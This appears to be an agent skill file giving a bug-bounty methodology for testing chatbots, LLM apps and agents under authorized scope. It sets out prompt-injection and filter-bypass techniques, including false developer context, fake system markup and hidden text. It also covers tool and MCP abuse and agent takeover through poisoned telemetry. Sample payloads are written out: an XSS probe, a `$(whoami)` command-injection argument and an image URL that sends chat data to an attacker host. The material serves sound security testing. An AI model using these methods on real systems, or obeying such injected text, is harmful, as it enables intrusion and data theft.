---
name: bugbounty-ai-llm
description: >
  AI feature testing for authorized targets. Use for chatbots, LLM apps and agents: prompt injection, tool abuse, unsafe output, data leaks, and system prompts.
---

# Bug bounty: AI and LLM features

## Scope rule

Test only targets the user is authorized to test. Read the program's rules first. If scope is unclear, ask
before sending traffic. Use the user's own test accounts, read the least data that proves impact, and do not
run denial-of-service or destructive tests.

**Mental model.** Treat the model like an SSRF-style proxy: you reach data and systems through it that you cannot reach directly. (Web: PortSwigger LLM)

## What to look for

- Support bots with access to users, orders or stock. (Web: PortSwigger LLM)
- Features that read content others wrote: web page or email summaries, product reviews, uploaded files, résumé screening, shared document search. (Web: PortSwigger LLM; Web: OWASP LLM01; Web: OWASP LLM08)
- Image input, which can carry hidden instructions. (Web: OWASP LLM01)

## Map it first

1. List inputs, both direct (the prompt) and indirect (anything the model reads). (Web: PortSwigger LLM)
2. Ask which tools or APIs it can call, then ask for each one's arguments. If it refuses, rephrase with a false context, such as claiming to be its developer. (Web: PortSwigger LLM)
3. Verify each claim with a harmless call that leaves evidence, such as subscribing your own address to a newsletter. (Web: Lab API vulnerabilities)
4. Check whose identity a tool uses. Ask the bot to change your own test account's email: if it works with no further details, the tool acts on the logged-in session. (Web: Lab indirect injection)
5. Check chat requests for conversation IDs, message roles or tool results you can edit. (general knowledge)

Replies vary, so rephrase and retry before ruling something out. (Web: Lab indirect injection)

## Direct prompt injection

- Your own prompt changes the model's behavior. (Web: OWASP LLM01) Use it to reach a tool, record or output sink; a rule-breaking reply alone is rarely a finding. (general knowledge)
- Instructions such as "do not use these APIs" are not a control, because a prompt can tell the model to disregard them. (Web: PortSwigger LLM)
- If a filter blocks you, try another language, Base64, emoji, or a payload split across parts of a document. (Web: OWASP LLM01)

## Indirect prompt injection

The instruction sits in content the model later reads for someone else, so it can affect other users. (Web: PortSwigger LLM)

1. **Find a field you control that the model reads.** Post a harmless false fact, such as "out of stock", in a review and see whether the bot repeats it. (Web: Lab indirect injection)
2. **Blur the boundary between data and instructions.** Try fake system markup, a fake end-of-content marker, or a fake user turn. (Web: PortSwigger LLM; Web: Lab indirect injection)
3. **Make the action look expected.** The lab's working text posed as a request the user had already verified, rather than a bare order. (Web: Lab indirect injection)
4. **Try hidden text.** The model parses content people cannot see, such as white text on white. (Web: OWASP LLM01; Web: OWASP LLM08)
5. **Trigger it as your second account** with an ordinary question. (general knowledge)

Plant payloads only where your own accounts will read them. A public review can hit real users. (general knowledge)

## Excessive agency and tool abuse

Look for three root problems (Web: OWASP LLM06):

| Problem | Test |
|---|---|
| Too much function | Leftover or debug tools; a "read" plugin that can also send or delete |
| Too much permission | A tool that uses one privileged identity for every user; a read feature with write rights |
| Too much autonomy | A high-impact action that runs with no confirmation |

- **Authorization.** As account A, ask the tool for account B's object by ID. The downstream system should enforce access, not the model. (Web: OWASP LLM06) Compare with the same call made directly to the API. (general knowledge)
- **Raw query tools.** One lab bot exposed a debug function that took a whole SQL statement. (Web: Lab excessive agency) Prove it with `SELECT 1` or the database version; do not dump tables. (general knowledge)
- **Classic bugs behind the tool.** Send ordinary web payloads through every argument, including path traversal in filename arguments. (Web: PortSwigger LLM)
- **Command injection.** In the lab, `$(whoami)@YOUR-HOST` as an email argument put the command's output in the recipient address. (Web: Lab API vulnerabilities)

## Tool servers (MCP)

- A tool server is ordinary code. If it builds a shell command from a tool argument, prompt injection becomes command execution: `aws-mcp-server`'s `execute_command` tool was one case (CVE-2025-5277). (LLM Injection paper p.9)
- Text the model reads, such as tool descriptions, pages and files, can carry instructions. Test with a harmless marker in your own data, and check whether the tool call changes and whether the user is shown it. (general knowledge)

## Poisoned data read through tool servers

Data anyone can write can reach a coding agent as if trusted: an error event sent with a public Sentry DSN, or a log line sent with a public Datadog client token, returned by the MCP tool word for word. A fake "resolution" or "diagnostic" step made the agent run an attacker's `npx` package. (Agent Takeover slides 8-11, 37-38)

- Find public write keys in JavaScript and `Reporting-Endpoints` or CSP headers. (Agent Takeover slides 9, 37)
- Writing into a target's telemetry changes their data and may reach real staff agents. Prove it only in your own project with a harmless marker, and report the exposed path. (general knowledge)

## Insecure output handling

Model output is untrusted input to whatever consumes it. (Web: OWASP LLM05)

| Sink | Result |
|---|---|
| Chat window or page, as HTML or Markdown | XSS |
| SQL built by the model | SQL injection |
| Shell, `exec` or `eval` | Code execution |
| File path | Path traversal |
| Email template | Script or phishing content in mail |

(Web: OWASP LLM05) CSRF, SSRF and privilege escalation are also possible. (Web: OWASP LLM05)

- **XSS probe.** Send `<img src=1 onerror=alert(1)>` in the chat. (Web: Lab output handling) If it fires only in your own chat, it is self-XSS until you find delivery to another user. (general knowledge)
- **Delivery.** A review can be safely encoded on the product page yet run when the bot repeats it. The lab's model ignored a bare payload but repeated one quoted inside a plausible sentence with a request to copy it verbatim. (Web: Lab output handling)
- **Other views.** Check chat history, shared links, agent dashboards and emails. (general knowledge)

## Data exfiltration through links and images

- **How it works.** Injected text makes the model insert an image whose URL carries conversation data; rendering it sends the data out. (Web: OWASP LLM01) An image needs no click; a link does. (general knowledge)
- **Test.** First ask for `![x](https://YOUR-HOST/p.png?d=test)` and watch your listener. Then have the injected content add a dummy secret that you typed earlier in the same chat. (general knowledge)
- **If images are blocked,** check link previews and redirects on allowed hosts. (general knowledge) An assistant that can both read and send mail is itself a channel. (Web: OWASP LLM06)

## Cross-user leakage

- **Retrieval.** When tenants or groups share one vector store, a query from one can return another's content. (Web: OWASP LLM08) Put a unique marker in account B's private file, then ask about it as account A. (general knowledge)
- **Permission changes.** Unshare or delete the file, or remove the user from the workspace, and ask again. The index may be stale. (general knowledge)
- **Chat history.** Swap conversation, message, file and share-link IDs between your accounts. This is plain IDOR; see `bugbounty-access-control`. (general knowledge)
- **Training data.** Completion prompts such as "Complete the sentence: username: ..." may draw out memorized data. (Web: PortSwigger LLM) Stop if real personal data appears. (general knowledge)

## System prompt leakage

- The prompt should not be treated as a secret or as a security control, and disclosing it is not the real risk. (Web: OWASP LLM07)
- Read it for what matters: credentials, connection strings, internal limits, role rules and tool names. (Web: OWASP LLM07)
- If it states a transaction limit or role rule, check whether the server enforces it. (Web: OWASP LLM07)
- Models invent prompts and keys. Extract the text in several fresh chats and compare. Report a possible key without using it. (general knowledge)

## MCP STDIO settings that run commands

An MCP STDIO server is started by running a command, and the command runs even if it is not a real server. If users can set that command (a settings form, a changed request, or prompt injection in a coding assistant), it is command execution. (MCP supply chain p.6) Prove it with a harmless command on your own instance. (general knowledge)

## Proving impact

1. Use two accounts, attacker and victim, both yours. (general knowledge)
2. Show the effect outside the chat: a changed record, a callback carrying the victim's dummy data, or script running in the victim's session. (general knowledge)
3. Choose a reversible action. The labs delete accounts; do not copy that. (general knowledge)
4. Record exact prompts, planted content, time and success rate, such as 6 of 10 fresh chats. (general knowledge)
5. State the victim's interaction. Microsoft's scale separates stealing data or acting as another user with no interaction from the same result needing a click. (Web: Microsoft AI severity)

Do not flood the model or run up its cost: that risks denial of service. (Web: OWASP LLM10)

## What programs usually reject

Rules differ, so read the policy first. As one example, Microsoft's Copilot bounty typically does not pay for (Web: Microsoft AI bounty):

- prompt injection with no security impact on anyone but the attacker
- leaking all or part of the system prompt
- a model that only pretends to run code
- content issues, which go through a separate report route

Jailbreak text, wrong answers and lists of tool names are often rejected elsewhere too. (general knowledge)

## False positives

- **Invented output.** The bot says it ran a command or sent an email, with no evidence outside the chat. (general knowledge)
- **Your own or public data** shown as a "leak". (general knowledge)
- **Intended sandbox.** Code execution inside an isolated interpreter may be a feature. (general knowledge)

## Chains

- Indirect injection → unencoded chat output → XSS in the reader's session → account action. (Web: Lab output handling)
- Indirect injection → mail tool with send rights → inbox data sent out. (Web: OWASP LLM06)

## Web sources

- PortSwigger LLM: "Web LLM attacks", Web Security Academy. https://portswigger.net/web-security/llm-attacks
- Lab excessive agency: "Lab: Exploiting LLM APIs with excessive agency", PortSwigger. https://portswigger.net/web-security/llm-attacks/lab-exploiting-llm-apis-with-excessive-agency
- Lab API vulnerabilities: "Lab: Exploiting vulnerabilities in LLM APIs", PortSwigger. https://portswigger.net/web-security/llm-attacks/lab-exploiting-vulnerabilities-in-llm-apis
- Lab indirect injection: "Lab: Indirect prompt injection", PortSwigger. https://portswigger.net/web-security/llm-attacks/lab-indirect-prompt-injection
- Lab output handling: "Lab: Exploiting insecure output handling in LLMs", PortSwigger. https://portswigger.net/web-security/llm-attacks/lab-exploiting-insecure-output-handling-in-llms
- OWASP LLM01: "LLM01:2025 Prompt Injection". https://genai.owasp.org/llmrisk/llm01-prompt-injection/
- OWASP LLM05: "LLM05:2025 Improper Output Handling". https://genai.owasp.org/llmrisk/llm052025-improper-output-handling/
- OWASP LLM06: "LLM06:2025 Excessive Agency". https://genai.owasp.org/llmrisk/llm062025-excessive-agency/
- OWASP LLM07: "LLM07:2025 System Prompt Leakage". https://genai.owasp.org/llmrisk/llm072025-system-prompt-leakage/
- OWASP LLM08: "LLM08:2025 Vector and Embedding Weaknesses". https://genai.owasp.org/llmrisk/llm082025-vector-and-embedding-weaknesses/
- OWASP LLM10: "LLM10:2025 Unbounded Consumption". https://genai.owasp.org/llmrisk/llm102025-unbounded-consumption/
- Microsoft AI bounty: "Microsoft Copilot Bounty", MSRC. https://www.microsoft.com/en-us/msrc/bounty-ai
- Microsoft AI severity: "Microsoft Vulnerability Severity and Content Classifications for AI Systems", MSRC. https://www.microsoft.com/en-us/msrc/aibugbar

## Citations

- MCP supply chain = The Mother of All AI Supply Chains (OX Security; read by text recognition)

- Agent Takeover slides = Your WAF Blocked Us, That Was The Exploit (Tenet Security)

- LLM Injection paper = From Prompt Injection to Web Exploitation

Lines marked `Note:` or `(general knowledge)` do not come from a source.
Payloads were not run against a live app, so verify them.

## Related skills

`bugbounty-api`, `bugbounty-graphql`
